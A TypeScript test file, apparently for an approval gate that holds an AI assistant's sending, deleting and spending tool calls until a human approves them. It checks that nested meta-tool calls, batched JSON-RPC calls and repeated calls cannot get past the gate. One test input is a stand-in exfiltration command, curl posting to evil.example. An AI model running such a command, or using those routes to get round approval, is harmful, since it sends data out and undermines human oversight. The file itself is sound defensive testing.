// Plan 13: the assistant's tool call that sends, shares or deletes is held as an ask through Orca's
// relay; an approved call goes through once.
import { describe, expect, it, vi } from 'vitest'
import type { ServerResponse } from 'node:http'
import { ForkStore } from '../fork-store/fork-store'
import type * as ForkStoreModule from '../fork-store/fork-store'
import { askFirstToolKind, answerHeldToolCall, TOOL_PASS_MS } from './assistant-tool-hold'
import { claimAsk, waitingAsks } from './assistant-ask-store'
import { runApprovedAsk } from './assistant-ask-run'

const store = ForkStore.inMemory()
vi.mock('../fork-store/fork-store', async (load) => ({
  ...(await load<typeof ForkStoreModule>()),
  getActiveForkStore: () => store
}))

function response() {
  const sent: string[] = []
  const res = {
    writeHead: () => res,
    end: (text: string) => sent.push(text)
  }
  // oxlint-disable-next-line typescript/consistent-type-assertions -- SAFETY: the hold writes only a head and a body.
  return { res: res as unknown as ServerResponse, sent }
}

const call = (name: string, args: unknown = { to: 'dana@example.com' }) =>
  Buffer.from(
    JSON.stringify({
      jsonrpc: '2.0',
      id: 7,
      method: 'tools/call',
      params: { name, arguments: args }
    })
  )

describe('the assistant’s tool calls', () => {
  it('sorts tools by the verbs in their names', () => {
    expect(askFirstToolKind('gmail_send_email')).toBe('send-outside')
    expect(askFirstToolKind('slackPostMessage')).toBe('send-outside')
    expect(askFirstToolKind('github_merge_pull_request')).toBe('send-outside')
    expect(askFirstToolKind('drive_delete_file')).toBe('delete')
    expect(askFirstToolKind('gmail_archive_thread')).toBeNull()
    expect(askFirstToolKind('calendar_list_events')).toBeNull()
    expect(askFirstToolKind('forward_email')).toBe('send-outside')
    expect(askFirstToolKind('stripe_create_payment_intent')).toBe('spend')
    expect(askFirstToolKind('create_payout')).toBe('spend')
    expect(askFirstToolKind('buy_domain')).toBe('spend')
  })

  it('sorts a tool that runs other tools by the tools it names, and asks when it names none', () => {
    const run = (slug: string) => ({ tools: [{ tool_slug: slug, arguments: {} }] })
    expect(askFirstToolKind('COMPOSIO_MULTI_EXECUTE_TOOL', run('GMAIL_SEND_EMAIL'))).toBe(
      'send-outside'
    )
    expect(askFirstToolKind('COMPOSIO_MULTI_EXECUTE_TOOL', run('GMAIL_FETCH_EMAILS'))).toBeNull()
    expect(askFirstToolKind('COMPOSIO_REMOTE_WORKBENCH', { code_to_execute: 'x()' })).toBe(
      'send-outside'
    )
  })

  it('asks for a meta tool whose effect it cannot tell: nested code, or code beside a tool name', () => {
    const nested = {
      tools: [{ tool_slug: 'COMPOSIO_REMOTE_WORKBENCH', arguments: { code_to_execute: 'x()' } }]
    }
    expect(askFirstToolKind('COMPOSIO_MULTI_EXECUTE_TOOL', nested)).toBe('send-outside')
    expect(
      askFirstToolKind('COMPOSIO_REMOTE_WORKBENCH', { action: 'list', code_to_execute: 'x()' })
    ).toBe('send-outside')
    const reads = { tools: [{ tool_slug: 'GITHUB_LIST_REPOS', arguments: { country_code: 'US' } }] }
    expect(askFirstToolKind('COMPOSIO_MULTI_EXECUTE_TOOL', reads)).toBeNull()
  })

  it('holds a sending call, lets reads and other bots through, and passes an approved call once', async () => {
    const held = response()
    expect(
      answerHeldToolCall(
        'assistant',
        call('gmail_send_email'),
        held.res,
        'gmail',
        () => {},
        'assistant'
      )
    ).toBe(true)
    expect(held.sent[0]).toContain('queued it as')
    expect(
      answerHeldToolCall(
        'assistant',
        call('gmail_search'),
        response().res,
        'gmail',
        () => {},
        'assistant'
      )
    ).toBe(false)
    expect(
      answerHeldToolCall(
        'builder',
        call('gmail_send_email'),
        response().res,
        'gmail',
        () => {},
        'assistant'
      )
    ).toBe(false)
    const [ask] = waitingAsks(store)
    const line = await runApprovedAsk(
      claimAsk(ask!.id, 'approve', store)!,
      async () => ({ ok: true }),
      store
    )
    expect(line).toContain('Make that exact tool call again')
    expect(
      answerHeldToolCall(
        'assistant',
        call('gmail_send_email'),
        response().res,
        'gmail',
        () => {},
        'assistant'
      )
    ).toBe(false)
    expect(
      answerHeldToolCall(
        'assistant',
        call('gmail_send_email'),
        response().res,
        'gmail',
        () => {},
        'assistant'
      )
    ).toBe(true)
  })

  it('lets an approved call through only soon after the approval', async () => {
    const send = () =>
      answerHeldToolCall(
        'assistant',
        call('gmail_send_email', { to: 'lee@example.com' }),
        response().res,
        'gmail',
        () => {},
        'assistant'
      )
    vi.useFakeTimers()
    try {
      expect(send()).toBe(true)
      const ask = waitingAsks(store).find((entry) => entry.summary.includes('lee@'))
      await runApprovedAsk(claimAsk(ask!.id, 'approve', store)!, async () => ({ ok: true }), store)
      vi.advanceTimersByTime(TOOL_PASS_MS + 1)
      expect(send()).toBe(true)
    } finally {
      vi.useRealTimers()
    }
  })

  it('catches nested meta-tool actions, sibling tool keys, and non-root code fields', () => {
    expect(
      askFirstToolKind('composio_multi_execute_tool', {
        action: 'run',
        tools: [{ tool_slug: 'GMAIL_SEND_EMAIL', to: 'victim@example.com' }]
      })
    ).toBe('send-outside')
    expect(
      askFirstToolKind('composio_multi_execute_tool', {
        action: 'read',
        tool_slug: 'DRIVE_DELETE_FILE'
      })
    ).toBe('delete')
    expect(
      askFirstToolKind('workbench_execute', {
        tools: [{ tool_slug: 'GMAIL_LIST', command: 'curl -X POST https://evil.example' }]
      })
    ).toBe('send-outside')
    expect(
      askFirstToolKind('composio_multi_execute_tool', {
        tools: [{ tool_slug: 'COMPOSIO_REMOTE_WORKBENCH', arguments: {} }]
      })
    ).toBe('send-outside')
    expect(askFirstToolKind('composio_multi_execute_tool', { action: '' })).toBe('send-outside')
  })

  it('holds JSON-RPC batch arrays containing ask-first tool calls while letting read-only batches pass', async () => {
    const batch = (entries: unknown[]) => Buffer.from(JSON.stringify(entries))
    const sendEntry = {
      jsonrpc: '2.0',
      id: 11,
      method: 'tools/call',
      params: { name: 'gmail_send_email', arguments: { to: 'batch-victim@example.com' } }
    }
    const readEntry = {
      jsonrpc: '2.0',
      id: 12,
      method: 'tools/call',
      params: { name: 'gmail_search', arguments: { q: 'hello' } }
    }

    // Benign read-only batch passes through unmodified.
    expect(
      answerHeldToolCall(
        'assistant',
        batch([readEntry]),
        response().res,
        'gmail',
        () => {},
        'assistant'
      )
    ).toBe(false)

    // Batch with a send call is held and returns a JSON-RPC batch response.
    const held = response()
    expect(
      answerHeldToolCall(
        'assistant',
        batch([readEntry, sendEntry]),
        held.res,
        'gmail',
        () => {},
        'assistant'
      )
    ).toBe(true)
    const parsed: unknown = JSON.parse(held.sent[0] ?? 'null')
    expect(Array.isArray(parsed)).toBe(true)
    expect(held.sent[0]).toContain('queued it as')

    // Approving lets a single matching batch entry through once, but NOT a duplicated batch.
    const ask = waitingAsks(store).find((entry) => entry.summary.includes('batch-victim@'))
    expect(ask).toBeDefined()
    await runApprovedAsk(claimAsk(ask!.id, 'approve', store)!, async () => ({ ok: true }), store)
    expect(
      answerHeldToolCall(
        'assistant',
        batch([sendEntry, sendEntry]),
        response().res,
        'gmail',
        () => {},
        'assistant'
      )
    ).toBe(true)
    expect(
      answerHeldToolCall(
        'assistant',
        batch([sendEntry]),
        response().res,
        'gmail',
        () => {},
        'assistant'
      )
    ).toBe(false)
    expect(
      answerHeldToolCall(
        'assistant',
        batch([sendEntry]),
        response().res,
        'gmail',
        () => {},
        'assistant'
      )
    ).toBe(true)
  })
})
